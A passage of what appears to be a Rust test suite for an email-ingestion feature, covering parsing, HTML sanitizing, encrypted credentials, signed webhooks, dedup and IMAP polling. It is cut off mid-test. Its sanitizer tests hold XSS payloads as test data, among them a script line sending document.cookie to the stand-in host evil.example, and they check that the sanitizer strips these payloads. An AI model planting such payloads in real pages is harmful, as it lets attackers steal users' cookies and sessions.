//! Comprehensive unit and integration tests for Email-to-Inbox ingestion:
//! - RFC 822 / `.eml` multipart, UTF-8 encoded subjects, JSON (Cloudflare / Postmark / generic),
//!   and `multipart/form-data` (Mailgun / Postal) parsing
//! - Hostile HTML/XSS sanitization (`<script>`, `<img onerror>`, `javascript:` links)
//! - Quoted reply & `-- ` signature stripping, capture token parsing
//! - AES-256-GCM credential encryption & masked GET responses
//! - Durable SQLite & in-memory `Message-ID` deduplication
//! - Inbound webhook auth (constant-time SHA-256 slug, HMAC-SHA256 signature, allowlist `403`,
//!   oversized `413`, invalid slug `401`)
//! - Mock `ImapClient` worker ingest, plus-address filter, dedup re-scan, Seen + Archive move
//! - Live WebSocket delta broadcast with `ActorType::Integration` & `ProcessingState::Inbox`

use std::collections::HashMap;
use std::sync::Arc;
use std::time::Duration;

use async_trait::async_trait;
use axum::body::Body;
use axum::http::header::{AUTHORIZATION, CONTENT_TYPE};
use axum::http::{Method, Request, StatusCode};
use futures_util::StreamExt;
use http_body_util::BodyExt;
use opending_core::{
    ActorType, CalendarDate, DomainAction, PlanningBucket, ProcessingState, Tag, TagId, TaskId,
    UserId,
};
use serde_json::{Value, json};
use tokio::net::TcpListener;
use tokio::time::timeout;
use tokio_tungstenite::connect_async;
use tokio_tungstenite::tungstenite::Message;
use tokio_tungstenite::tungstenite::client::IntoClientRequest;
use tower::ServiceExt;

use crate::app::{AppState, build_app};
use crate::auth::AuthConfig;
use crate::auth::crypto::{generate_pat, now_timestamp};
use crate::config::ServerConfig;
use crate::db::{PersonalAccessToken, Repository, SqliteRepository, User, UserRole};
use crate::email_ingest::crypto::{
    EMAIL_WEBHOOK_SIGNATURE_HEADER, EmailCrypto, compute_hmac_sha256_hex,
    verify_hmac_sha256_signature, verify_webhook_slug,
};
use crate::email_ingest::dedup::{
    DedupOutcome, EmailIngestStore, StoredEmailSettings, StoredImapConfig,
};
use crate::email_ingest::error::EmailIngestError;
use crate::email_ingest::imap::{
    ImapClient, ImapPollContext, ReconnectBackoff, imap_quote, parse_imap_literal_size,
    poll_imap_mailbox_once,
};
use crate::email_ingest::parse::{
    MAX_BODY_BYTES, MAX_RAW_PAYLOAD_BYTES, ParseOptions, email_to_task, html_to_clean_markdown,
    matches_sender_allowlist, parse_json_webhook, parse_rfc822, strip_quotes_and_signature,
    strip_subject_prefixes,
};
use crate::email_ingest::routes::{
    EmailInboxView, GetEmailIntegrationResponse, InboundEmailResponse, RotateEmailResponse,
};
use crate::email_ingest::{EmailIngestState, current_utc_calendar_date};
use crate::realtime::{LiveDeltaEvent, RealtimeHub};

const TEST_MASTER_SECRET: &[u8] = b"test-opending-master-secret-key-32-bytes-minimum!";

async fn test_app_state() -> (AppState, Arc<dyn Repository>) {
    let repo: Arc<dyn Repository> = Arc::new(
        SqliteRepository::connect("sqlite::memory:", 1)
            .await
            .expect("in-memory sqlite"),
    );
    let config = ServerConfig {
        database_url: "sqlite::memory:".to_string(),
        public_url: "https://tasks.example.com".to_string(),
        ..ServerConfig::default()
    };
    let auth_config = AuthConfig::from_server_config(&config);
    let state = AppState::new(
        config,
        Arc::clone(&repo),
        auth_config,
        RealtimeHub::default(),
    )
    .expect("app state")
    .with_email_ingest(
        EmailIngestState::in_memory_with_secret(TEST_MASTER_SECRET).expect("email ingest state"),
    );
    (state, repo)
}

async fn create_user_and_pat(state: &AppState, email: &str, username: &str) -> (UserId, String) {
    let now = now_timestamp();
    let user_id = UserId::new();
    state
        .repo
        .create_user(&User {
            id: user_id,
            email: email.to_string(),
            username: username.to_string(),
            display_name: "Test User".to_string(),
            password_hash: None,
            role: UserRole::Member,
            disabled_at: None,
            created_at: now,
            updated_at: now,
        })
        .await
        .expect("create user");

    let generated = generate_pat();
    state
        .repo
        .create_pat(&PersonalAccessToken {
            id: uuid::Uuid::now_v7(),
            user_id,
            name: "email-test-pat".to_string(),
            token_prefix: generated.prefix,
            token_hash: generated.hash,
            scopes: vec![
                "read".to_string(),
                "write_tasks".to_string(),
                "sync".to_string(),
            ],
            expires_at: None,
            revoked_at: None,
            last_used_at: None,
            created_at: now,
        })
        .await
        .expect("create PAT");

    (user_id, generated.plaintext)
}

async fn read_json<T: serde::de::DeserializeOwned>(resp: axum::response::Response) -> T {
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    serde_json::from_slice(&bytes).unwrap_or_else(|err| {
        panic!(
            "failed to decode JSON: {err}; raw={}",
            String::from_utf8_lossy(&bytes)
        )
    })
}

// ============================================================================
// 1. Parser, UTF-8 Subject, Capture Tokens & HTML Sanitizer Tests
// ============================================================================

#[test]
fn parses_multipart_eml_with_utf8_subject_tokens_and_strips_quotes_and_signature() {
    // Subject: "Re: Fwd: =?UTF-8?B?Q2Fmw6kgcmV2aWV3?= #work ~30m !2026-12-05 tomorrow"
    // Base64("Café review") = Q2Fmw6kgcmV2aWV3
    let raw_eml = concat!(
        "From: \"Ada Lovelace\" <Ada@Example.COM>\r\n",
        "To: tasks+opending@example.com\r\n",
        "Subject: Re: Fwd: =?UTF-8?B?Q2Fmw6kgcmV2aWV3?= #work ~30m !2026-12-05 tomorrow\r\n",
        "Message-ID: <CAF-12345@mail.example.com>\r\n",
        "MIME-Version: 1.0\r\n",
        "Content-Type: multipart/alternative; boundary=\"b1\"\r\n",
        "\r\n",
        "--b1\r\n",
        "Content-Type: text/plain; charset=UTF-8\r\n",
        "\r\n",
        "Please finalize the quarterly design notes.\r\n",
        "\r\n",
        "On Fri, Nov 27, 2026 at 10:00 AM Bob <bob@example.com> wrote:\r\n",
        "> Previous message line 1\r\n",
        "> Previous message line 2\r\n",
        "\r\n",
        "-- \r\n",
        "Ada Lovelace\r\n",
        "Analytical Engine Corp\r\n",
        "--b1\r\n",
        "Content-Type: text/html; charset=UTF-8\r\n",
        "\r\n",
        "<html><body><p>HTML fallback</p><script>alert(1)</script></body></html>\r\n",
        "--b1--\r\n",
    );

    let parsed_email = parse_rfc822(raw_eml.as_bytes()).expect("parse multipart eml");
    assert_eq!(parsed_email.from, "ada@example.com");
    assert_eq!(parsed_email.to, vec!["tasks+opending@example.com"]);
    assert!(parsed_email.subject.contains("Café review"));
    assert_eq!(
        parsed_email.message_id.as_deref(),
        Some("CAF-12345@mail.example.com")
    );

    let today = CalendarDate::new(2026, 11, 28).unwrap();
    let task = email_to_task(&parsed_email, &ParseOptions::new(today)).expect("email to task");

    assert_eq!(task.title, "Café review");
    assert_eq!(task.tags, vec!["work"]);
    assert_eq!(task.effort_minutes, Some(30));
    assert_eq!(task.deadline, Some(CalendarDate::new(2026, 12, 5).unwrap()));
    assert_eq!(
        task.when.map(|w| w.planning),
        Some(PlanningBucket::Scheduled(
            CalendarDate::new(2026, 11, 29).unwrap()
        ))
    );
    assert!(
        task.notes
            .starts_with("From: Ada Lovelace <ada@example.com>\n\n")
    );
    assert!(
        task.notes
            .contains("Please finalize the quarterly design notes.")
    );
    assert!(!task.notes.contains("Previous message"));
    assert!(!task.notes.contains("Analytical Engine Corp"));
    assert!(!task.notes.contains("<script"));
}

#[test]
fn html_sanitizer_strips_hostile_xss_and_preserves_clean_markdown() {
    let hostile_html = r#"
        <html>
          <head><title>Hidden Head</title><style>body { display: none; }</style></head>
          <body>
            <h1>Release Checklist</h1>
            <p>Review <strong>deployment</strong> &amp; <em>metrics</em>.</p>
            <script type="text/javascript">window.location='https://evil.example/steal?c='+document.cookie</script>
            <img src="x" onerror="alert('xss')" />
            <svg onload="alert('svg')"><script>evil()</script></svg>
            <iframe src="https://evil.example/phish"></iframe>
            <ul>
              <li>Check <a href="https://docs.opending.dev/guide" onclick="steal()">Docs Guide</a></li>
              <li>Evil <a href="javascript:alert(1)">Click Me</a></li>
              <li>Obfuscated <a href="java&#x73;cript:alert(2)">Sneaky Link</a></li>
              <li>Data URI <a href="data:text/html,<script>alert(3)</script>">Data Link</a></li>
            </ul>
            <p>-- <br>Sent from Mobile</p>
          </body>
        </html>
    "#;

    let md = html_to_clean_markdown(hostile_html);
    let cleaned = strip_quotes_and_signature(&md);

    assert!(cleaned.contains("# Release Checklist"));
    assert!(cleaned.contains("**deployment**"));
    assert!(cleaned.contains("*metrics*"));
    assert!(cleaned.contains("[Docs Guide](https://docs.opending.dev/guide)"));
    // Unsafe links keep visible text only, zero javascript:/data: hrefs.
    assert!(cleaned.contains("Click Me"));
    assert!(cleaned.contains("Sneaky Link"));
    assert!(!cleaned.to_ascii_lowercase().contains("javascript:"));
    assert!(!cleaned.to_ascii_lowercase().contains("data:text/html"));
    assert!(!cleaned.to_ascii_lowercase().contains("<script"));
    assert!(!cleaned.to_ascii_lowercase().contains("onerror"));
    assert!(!cleaned.to_ascii_lowercase().contains("onload"));
    assert!(!cleaned.to_ascii_lowercase().contains("onclick"));
    assert!(!cleaned.to_ascii_lowercase().contains("<img"));
    assert!(!cleaned.to_ascii_lowercase().contains("<iframe"));
    assert!(!cleaned.to_ascii_lowercase().contains("<svg"));
    assert!(!cleaned.contains("document.cookie"));
    assert!(!cleaned.contains("display: none"));
    assert!(!cleaned.contains("Hidden Head"));
    assert!(!cleaned.contains("Sent from Mobile"));
}

#[test]
fn parses_json_webhooks_for_postmark_cloudflare_and_generic() {
    // Postmark format
    let postmark = json!({
        "FromFull": { "Email": "PM@Acme.io", "Name": "Postmark Sender" },
        "To": "inbox@tasks.example.com",
        "Subject": "Re: Invoice #42",
        "TextBody": "Please pay invoice #42.\n\n-- \nSignature",
        "MessageID": "<pm-99@postmark.test>"
    });
    let pm_email = parse_json_webhook(&serde_json::to_vec(&postmark).unwrap()).unwrap();
    assert_eq!(pm_email.from, "pm@acme.io");
    assert_eq!(
        pm_email.message_id.as_deref(),
        Some("<pm-99@postmark.test>")
    );
    assert_eq!(strip_subject_prefixes(&pm_email.subject), "Invoice #42");

    // Cloudflare Email Workers format with raw RFC822
    let cf_raw = "From: cf@example.org\r\nSubject: =?UTF-8?Q?Deploy_v2_=F0=9F=9A=80?=\r\nMessage-ID: <cf-1@edge>\r\n\r\nShip it!";
    let cf_payload = json!({
        "from": "cf@example.org",
        "to": "secret@inbound.example.com",
        "raw": cf_raw
    });
    let cf_email = parse_json_webhook(&serde_json::to_vec(&cf_payload).unwrap()).unwrap();
    assert_eq!(cf_email.from, "cf@example.org");
    assert_eq!(cf_email.subject, "Deploy v2 🚀");
    assert_eq!(cf_email.text_body.as_deref(), Some("Ship it!"));

    // Allowlist matching checks
    let rules = vec!["alice@example.com".to_string(), "@trusted.org".to_string()];
    assert!(matches_sender_allowlist("ALICE@Example.com", &rules));
    assert!(matches_sender_allowlist("bob@trusted.org", &rules));
    assert!(!matches_sender_allowlist("eve@evil.org", &rules));
    assert!(matches_sender_allowlist("anyone@anywhere.net", &[]));
}

// ============================================================================
// 2. AES-256-GCM Crypto & Durable SQLite Deduplication Tests
// ============================================================================

#[test]
fn aes_256_gcm_round_trip_uses_unique_nonces_and_rejects_tampering() {
    let crypto = EmailCrypto::from_secret_key(TEST_MASTER_SECRET).expect("derive key");
    let other_crypto = EmailCrypto::from_secret_key(b"completely-different-secret-key").unwrap();

    let plaintext = "imap-app-password-s3cr3t!";
    let ct1 = crypto.encrypt_secret(plaintext).expect("encrypt 1");
    let ct2 = crypto.encrypt_secret(plaintext).expect("encrypt 2");

    assert_ne!(
        ct1, ct2,
        "fresh 96-bit nonce must produce distinct ciphertexts"
    );
    assert!(
        !ct1.contains(plaintext),
        "ciphertext must never contain plaintext"
    );
    assert_eq!(crypto.decrypt_secret(&ct1).unwrap(), plaintext);
    assert_eq!(crypto.decrypt_secret(&ct2).unwrap(), plaintext);

    // Wrong key must fail authentication.
    assert!(other_crypto.decrypt_secret(&ct1).is_err());

    // Tampered ciphertext must fail authentication.
    let mut tampered = ct1.clone();
    let last = tampered.pop().unwrap();
    tampered.push(if last == 'A' { 'B' } else { 'A' });
    assert!(crypto.decrypt_secret(&tampered).is_err());

    // HMAC-SHA256 signature verification
    let body = br#"{"from":"a@b.com","subject":"Hi"}"#;
    let sig = compute_hmac_sha256_hex("wh-secret", body);
    assert!(verify_hmac_sha256_signature(
        "wh-secret",
        body,
        &format!("sha256={sig}")
    ));
    assert!(verify_hmac_sha256_signature("wh-secret", body, &sig));
    assert!(!verify_hmac_sha256_signature(
        "wrong-secret",
        body,
        &format!("sha256={sig}")
    ));
    assert!(!verify_hmac_sha256_signature(
        "wh-secret",
        b"tampered",
        &format!("sha256={sig}")
    ));
}

#[tokio::test]
async fn durable_sqlite_dedup_persists_message_ids_across_restarts() {
    let tmp_dir =
        std::env::temp_dir().join(format!("opending-email-dedup-{}", uuid::Uuid::now_v7()));
    std::fs::create_dir_all(&tmp_dir).unwrap();
    let db_path = tmp_dir.join("email_dedup.db");
    let db_url = format!("sqlite://{}?mode=rwc", db_path.display());

    let user_id = UserId::new();
    let other_user = UserId::new();
    let first_task_id = TaskId::new();
    let retry_task_id = TaskId::new();
    let msg_id = "<Unique-MSG-42@Example.COM>";

    // First instance claims Message-ID.
    {
        let store = EmailIngestStore::connect_sqlite(&db_url).await.unwrap();
        let outcome = store
            .try_claim_message_id(user_id, msg_id, first_task_id)
            .await
            .unwrap();
        assert_eq!(outcome, DedupOutcome::Accepted);
    }

    // Re-open fresh store pointing at the same SQLite file — retry MUST deduplicate.
    {
        let store = EmailIngestStore::connect_sqlite(&db_url).await.unwrap();
        let dup = store
            .try_claim_message_id(user_id, "unique-msg-42@example.com", retry_task_id)
            .await
            .unwrap();
        assert_eq!(
            dup,
            DedupOutcome::Duplicate {
                existing_task_id: first_task_id
            }
        );

        // Different user with same Message-ID is isolated and accepted.
        let other = store
            .try_claim_message_id(other_user, msg_id, retry_task_id)
            .await
            .unwrap();
        assert_eq!(other, DedupOutcome::Accepted);
    }

    let _ = std::fs::remove_dir_all(&tmp_dir);
}

// ============================================================================
// 3. Management API + Inbound HTTP Webhook (JSON, Multipart, RFC822, Security)
// ============================================================================

#[tokio::test]
async fn management_api_masks_imap_password_and_webhook_enforces_security_guards() {
    let (state, repo) = test_app_state().await;
    let (user_id, pat) = create_user_and_pat(&state, "inbox-owner@example.com", "owner").await;

    // Seed an existing tag `#urgent` so subject token binding can be verified.
    let urgent_tag_id = TagId::new();
    let now = crate::auth::crypto::now_timestamp();
    repo.upsert_tag(
        user_id,
        &Tag {
            id: urgent_tag_id,
            name: "urgent".to_string(),
            parent_id: None,
            shortcut_slot: None,
            created_at: now,
            updated_at: now,
        },
    )
    .await
    .unwrap();

    let app = build_app(state.clone());

    // 1. Rotate creates inbox and returns plaintext secret_slug + webhook_secret ONCE.
    let rotate_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri("/api/v1/integrations/email/rotate")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "label": "Work Capture",
                        "rotate_webhook_secret": true
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(rotate_resp.status(), StatusCode::CREATED);
    let rotated: RotateEmailResponse = read_json(rotate_resp).await;
    assert!(rotated.secret_slug.starts_with("od_eml_"));
    assert!(rotated.webhook_url.ends_with(&rotated.secret_slug));
    let webhook_secret = rotated.webhook_secret.clone().expect("returned once");

    // Verify stored hash matches via constant-time helper.
    let db_inboxes = repo.list_email_inboxes(user_id).await.unwrap();
    assert_eq!(db_inboxes.len(), 1);
    assert!(verify_webhook_slug(
        &rotated.secret_slug,
        &db_inboxes[0].address_token_hash
    ));

    // 2. PUT settings with allowlist + encrypted IMAP password.
    let imap_secret_pw = "super-secret-imap-password-999!";
    let put_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::PUT)
                .uri("/api/v1/integrations/email/settings")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "sender_allowlist": ["boss@acme.com", "@trusted.dev"],
                        "parse_capture_tokens": true,
                        "imap": {
                            "enabled": true,
                            "host": "imap.fastmail.com",
                            "port": 993,
                            "username": "owner@fastmail.com",
                            "password": imap_secret_pw,
                            "folder": "INBOX",
                            "archive_folder": "Archive",
                            "plus_address_filter": "+opending"
                        }
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(put_resp.status(), StatusCode::OK);
    let put_raw = put_resp.into_body().collect().await.unwrap().to_bytes();
    let put_text = String::from_utf8_lossy(&put_raw);
    assert!(
        !put_text.contains(imap_secret_pw),
        "PUT response must NEVER echo plaintext IMAP password"
    );
    assert!(
        !put_text.contains(&rotated.secret_slug),
        "PUT response must NEVER echo plaintext webhook slug"
    );
    let updated: EmailInboxView = serde_json::from_slice(&put_raw).unwrap();
    assert!(updated.imap.as_ref().unwrap().has_password);

    // 3. GET /api/v1/integrations/email NEVER returns plaintext IMAP password or secret slug.
    let get_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::GET)
                .uri("/api/v1/integrations/email")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(get_resp.status(), StatusCode::OK);
    let get_raw = get_resp.into_body().collect().await.unwrap().to_bytes();
    let get_text = String::from_utf8_lossy(&get_raw);
    assert!(!get_text.contains(imap_secret_pw));
    assert!(!get_text.contains(&rotated.secret_slug));
    assert!(!get_text.contains(&webhook_secret));
    let fetched: GetEmailIntegrationResponse = serde_json::from_slice(&get_raw).unwrap();
    let view = fetched.inbox.expect("inbox present");
    assert_eq!(view.sender_allowlist, vec!["boss@acme.com", "@trusted.dev"]);
    assert!(view.has_webhook_secret);
    assert!(view.imap.as_ref().unwrap().has_password);

    // 4. Invalid secret slug -> 401 Unauthorized.
    let bad_slug_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri("/api/v1/inbound/email/od_eml_definitely_invalid_slug")
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(r#"{"from":"boss@acme.com","subject":"Hi"}"#))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(bad_slug_resp.status(), StatusCode::UNAUTHORIZED);

    // 5. Missing/invalid HMAC signature -> 401 Unauthorized.
    let body_bytes = serde_json::to_vec(&json!({
        "from": "boss@acme.com",
        "subject": "Ship Q4 roadmap #urgent ~45m",
        "html": "<p>Review ASAP</p><script>alert(1)</script><img src=x onerror=alert(2)>",
        "message_id": "<roadmap-1@acme.com>"
    }))
    .unwrap();

    let unsigned_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(body_bytes.clone()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(unsigned_resp.status(), StatusCode::UNAUTHORIZED);

    // 6. Disallowed sender with valid HMAC signature -> 403 Forbidden.
    let evil_body = serde_json::to_vec(&json!({
        "from": "spammer@evil.example",
        "subject": "Free prize",
        "text": "Click here",
        "message_id": "<spam-1@evil.example>"
    }))
    .unwrap();
    let evil_sig = format!(
        "sha256={}",
        compute_hmac_sha256_hex(&webhook_secret, &evil_body)
    );
    let disallowed_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(CONTENT_TYPE, "application/json")
                .header(EMAIL_WEBHOOK_SIGNATURE_HEADER, evil_sig)
                .body(Body::from(evil_body))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(disallowed_resp.status(), StatusCode::FORBIDDEN);

    // 7. Oversized body (> 64 KB) -> 413 Payload Too Large.
    let huge_body = serde_json::to_vec(&json!({
        "from": "boss@acme.com",
        "subject": "Huge email",
        "text": "A".repeat(MAX_BODY_BYTES + 1024),
        "message_id": "<huge-1@acme.com>"
    }))
    .unwrap();
    let huge_sig = format!(
        "sha256={}",
        compute_hmac_sha256_hex(&webhook_secret, &huge_body)
    );
    let oversized_body_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(CONTENT_TYPE, "application/json")
                .header(EMAIL_WEBHOOK_SIGNATURE_HEADER, huge_sig)
                .body(Body::from(huge_body))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(oversized_body_resp.status(), StatusCode::PAYLOAD_TOO_LARGE);

    // 8. Oversized raw payload (> 1 MB) -> 413 Payload Too Large.
    let huge_raw = vec![b'X'; MAX_RAW_PAYLOAD_BYTES + 64];
    let oversized_raw_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(CONTENT_TYPE, "message/rfc822")
                .body(Body::from(huge_raw))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(oversized_raw_resp.status(), StatusCode::PAYLOAD_TOO_LARGE);

    // 9. Valid signed webhook -> 201 Created + sanitized Inbox task with tag & effort.
    let valid_sig = format!(
        "sha256={}",
        compute_hmac_sha256_hex(&webhook_secret, &body_bytes)
    );
    let ok_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(CONTENT_TYPE, "application/json")
                .header(EMAIL_WEBHOOK_SIGNATURE_HEADER, valid_sig.clone())
                .body(Body::from(body_bytes.clone()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(ok_resp.status(), StatusCode::CREATED);
    let ingested: InboundEmailResponse = read_json(ok_resp).await;
    assert_eq!(ingested.status, "ingested");
    assert!(!ingested.deduplicated);

    let tasks = repo.list_tasks_by_owner(user_id, false).await.unwrap();
    assert_eq!(tasks.len(), 1);
    assert_eq!(tasks[0].id, ingested.task_id);
    assert_eq!(tasks[0].title, "Ship Q4 roadmap");
    assert_eq!(tasks[0].processing, ProcessingState::Inbox);
    assert_eq!(tasks[0].effort_minutes, Some(45));
    assert!(tasks[0].tag_ids.contains(&urgent_tag_id));
    assert!(tasks[0].notes.contains("From: boss@acme.com"));
    assert!(tasks[0].notes.contains("Review ASAP"));
    assert!(!tasks[0].notes.contains("<script"));
    assert!(!tasks[0].notes.contains("onerror"));

    // 10. Duplicate Message-ID webhook retry -> 200 OK idempotent, STILL only 1 task!
    let retry_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(CONTENT_TYPE, "application/json")
                .header(EMAIL_WEBHOOK_SIGNATURE_HEADER, valid_sig)
                .body(Body::from(body_bytes))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(retry_resp.status(), StatusCode::OK);
    let dup: InboundEmailResponse = read_json(retry_resp).await;
    assert_eq!(dup.status, "duplicate");
    assert!(dup.deduplicated);
    assert_eq!(dup.task_id, ingested.task_id);
    assert_eq!(
        repo.list_tasks_by_owner(user_id, false)
            .await
            .unwrap()
            .len(),
        1
    );

    // 11. Mailgun multipart/form-data webhook from @trusted.dev -> 201 Created!
    let boundary = "----OpenDingBoundary7MA4YWxkTrZu0gW";
    let multipart_body = format!(
        "--{boundary}\r\n\
         Content-Disposition: form-data; name=\"sender\"\r\n\r\n\
         ci@trusted.dev\r\n\
         --{boundary}\r\n\
         Content-Disposition: form-data; name=\"subject\"\r\n\r\n\
         Nightly build check\r\n\
         --{boundary}\r\n\
         Content-Disposition: form-data; name=\"stripped-text\"\r\n\r\n\
         All checks green.\r\n\
         --{boundary}\r\n\
         Content-Disposition: form-data; name=\"Message-Id\"\r\n\r\n\
         <mg-101@trusted.dev>\r\n\
         --{boundary}--\r\n"
    );
    let mp_sig = format!(
        "sha256={}",
        compute_hmac_sha256_hex(&webhook_secret, multipart_body.as_bytes())
    );
    let mp_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri(format!("/api/v1/inbound/email/{}", rotated.secret_slug))
                .header(
                    CONTENT_TYPE,
                    format!("multipart/form-data; boundary={boundary}"),
                )
                .header(EMAIL_WEBHOOK_SIGNATURE_HEADER, mp_sig)
                .body(Body::from(multipart_body))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(mp_resp.status(), StatusCode::CREATED);
    assert_eq!(
        repo.list_tasks_by_owner(user_id, false)
            .await
            .unwrap()
            .len(),
        2
    );

    // 12. DELETE /api/v1/integrations/email/{id} -> 204 No Content & slug no longer accepted.
    let del_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::DELETE)
                .uri(format!("/api/v1/integrations/email/{}", view.id))
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(del_resp.status(), StatusCode::NO_CONTENT);
    assert!(repo.list_email_inboxes(user_id).await.unwrap().is_empty());
}

// ============================================================================
// 4. Mock ImapClient Worker Tests (Decrypt, Plus-Address, Dedup, Seen, Archive)
// ============================================================================

struct MockImapClient {
    logged_in_credentials: Option<(String, String)>,
    selected_folder: Option<String>,
    messages: HashMap<u32, Vec<u8>>,
    unseen_uids: Vec<u32>,
    marked_seen: Vec<u32>,
    moved_to: Vec<(u32, String)>,
    logged_out: bool,
}

impl MockImapClient {
    fn new(messages: Vec<(u32, Vec<u8>)>) -> Self {
        let unseen_uids = messages.iter().map(|(uid, _)| *uid).collect();
        let map = messages.into_iter().collect();
        Self {
            logged_in_credentials: None,
            selected_folder: None,
            messages: map,
            unseen_uids,
            marked_seen: Vec::new(),
            moved_to: Vec::new(),
            logged_out: false,
        }
    }
}

#[async_trait]
impl ImapClient for MockImapClient {
    async fn login(&mut self, username: &str, password: &str) -> Result<(), EmailIngestError> {
        self.logged_in_credentials = Some((username.to_string(), password.to_string()));
        Ok(())
    }

    async fn select(&mut self, folder: &str) -> Result<(), EmailIngestError> {
        self.selected_folder = Some(folder.to_string());
        Ok(())
    }

    async fn uid_search_unseen(&mut self) -> Result<Vec<u32>, EmailIngestError> {
        Ok(self.unseen_uids.clone())
    }

    async fn uid_fetch_rfc822(&mut self, uid: u32) -> Result<Vec<u8>, EmailIngestError> {
        self.messages
            .get(&uid)
            .cloned()
            .ok_or_else(|| EmailIngestError::Imap(format!("unknown uid {uid}")))
    }

    async fn uid_mark_seen(&mut self, uid: u32) -> Result<(), EmailIngestError> {
        self.marked_seen.push(uid);
        Ok(())
    }

    async fn uid_move_to_folder(
        &mut self,
        uid: u32,
        dest_folder: &str,
    ) -> Result<(), EmailIngestError> {
        self.moved_to.push((uid, dest_folder.to_string()));
        Ok(())
    }

    async fn idle_wait(&mut self, _wait_duration: Duration) -> Result<bool, EmailIngestError> {
        Ok(false)
    }

    async fn logout(&mut self) -> Result<(), EmailIngestError> {
        self.logged_out = true;
        Ok(())
    }
}

#[tokio::test]
async fn mock_imap_worker_decrypts_password_filters_plus_address_dedups_and_archives() {
    let (state, repo) = test_app_state().await;
    let (user_id, _pat) = create_user_and_pat(&state, "imap-user@example.com", "imapuser").await;

    let now = crate::auth::crypto::now_timestamp();
    let inbox = crate::db::EmailInbox {
        id: uuid::Uuid::now_v7(),
        user_id,
        address_token_hash: crate::email_ingest::crypto::hash_webhook_slug("od_eml_imap_test"),
        label: "Fastmail IMAP".to_string(),
        target_project_id: None,
        enabled: true,
        created_at: now,
        updated_at: now,
    };
    repo.upsert_email_inbox(&inbox).await.unwrap();

    let plaintext_pw = "fastmail-app-pw-decrypted-ok";
    let enc_pw = state
        .email_ingest
        .crypto
        .encrypt_secret(plaintext_pw)
        .unwrap();

    let imap_cfg = StoredImapConfig {
        enabled: true,
        host: "imap.fastmail.com".to_string(),
        port: 993,
        username: "me@fastmail.com".to_string(),
        password_enc: Some(enc_pw),
        folder: "INBOX".to_string(),
        archive_folder: Some("Archive/OpenDing".to_string()),
        plus_address_filter: Some("+opending".to_string()),
        poll_interval_secs: 60,
        use_idle: true,
    };
    let settings = StoredEmailSettings {
        user_id,
        masked_slug_preview: "od_eml_imap••••test".to_string(),
        webhook_secret_enc: None,
        sender_allowlist: Vec::new(),
        strip_reply_forward_prefixes: true,
        parse_capture_tokens: true,
        imap: Some(imap_cfg.clone()),
    };

    let matching_eml = concat!(
        "From: vendor@example.com\r\n",
        "To: me+opending@fastmail.com\r\n",
        "Subject: Renew domain certificate ~15m\r\n",
        "Message-ID: <imap-msg-100@example.com>\r\n",
        "\r\n",
        "Certificate expires in 14 days.\r\n",
    );
    let non_matching_eml = concat!(
        "From: newsletter@example.com\r\n",
        "To: me@fastmail.com\r\n",
        "Subject: Weekly digest\r\n",
        "Message-ID: <imap-msg-200@example.com>\r\n",
        "\r\n",
        "Not addressed to +opending.\r\n",
    );

    let mut client = MockImapClient::new(vec![
        (10, matching_eml.as_bytes().to_vec()),
        (11, non_matching_eml.as_bytes().to_vec()),
    ]);

    let poll_ctx = ImapPollContext {
        ingest: state.email_ingest.clone(),
        repo: Arc::clone(&repo),
        sync: Arc::clone(&state.sync),
    };
    let today = current_utc_calendar_date();
    let report =
        poll_imap_mailbox_once(&poll_ctx, &inbox, &settings, &imap_cfg, &mut client, today)
            .await
            .expect("first poll");

    assert_eq!(
        client.logged_in_credentials,
        Some(("me@fastmail.com".to_string(), plaintext_pw.to_string()))
    );
    assert_eq!(client.selected_folder.as_deref(), Some("INBOX"));
    assert!(client.logged_out);
    assert_eq!(report.unseen_found, 2);
    assert_eq!(report.ingested, 1);
    assert_eq!(report.deduplicated, 0);
    assert_eq!(report.skipped_plus_address, 1);
    assert_eq!(report.marked_seen, 1);
    assert_eq!(report.archived, 1);
